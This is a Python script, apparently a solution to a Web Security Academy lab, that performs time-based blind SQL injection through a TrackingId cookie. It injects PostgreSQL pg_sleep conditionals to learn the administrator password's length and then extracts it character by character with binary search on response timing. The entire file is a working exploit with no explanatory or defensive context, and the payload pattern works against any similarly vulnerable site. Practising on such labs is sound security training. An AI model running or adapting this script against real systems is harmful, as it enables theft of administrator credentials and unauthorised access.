import requests

url = "https://0ae000f5046e104883a90a9c000a001a.web-security-academy.net/filter?category=Lifestyle"

pass_size = 0

password = ""

ok = False

letters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

session = requests.Session()

cookies = {
    "TrackingId": "lf6dph8ACEta9pCb",
    "session":"fhBCTIY2IsEmhilomg3g46kWtxFSvpeJ"
}

def get_pass_size():
    while True:
        global pass_size
        pass_size += 1
        cookies["TrackingId"] = f"lf6dph8ACEta9pCb'||(SELECT CASE WHEN LENGTH(password)={pass_size} THEN pg_sleep(0.2) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--"
        response = session.get(url, cookies=cookies)
        print(response.elapsed.total_seconds())
        if response.elapsed.total_seconds() >= 0.4:
            ok = True
            break
    return ok


if (get_pass_size()):
    print(f"PASSWORD SIZE FOUND: {pass_size}")
    for i in range(pass_size):
        low, high = 32, 126
        while low < high:
            mid = (low + high) // 2
            cookies["TrackingId"] = f"lf6dph8ACEta9pCb'||(SELECT CASE WHEN ASCII(SUBSTRING(password, {i + 1}, 1)) > {mid} THEN pg_sleep(0.2) ELSE pg_sleep(0) END FROM users WHERE username='administrator')--"
            response = session.get(url, cookies=cookies)
            if response.elapsed.total_seconds() >= 0.4:
                low = mid+1
            else:
                high = mid
        char = chr(low)
        print(f"Character {i+1} found: {char}")
        password+=char

print(f"Password for administrator is: {password}")
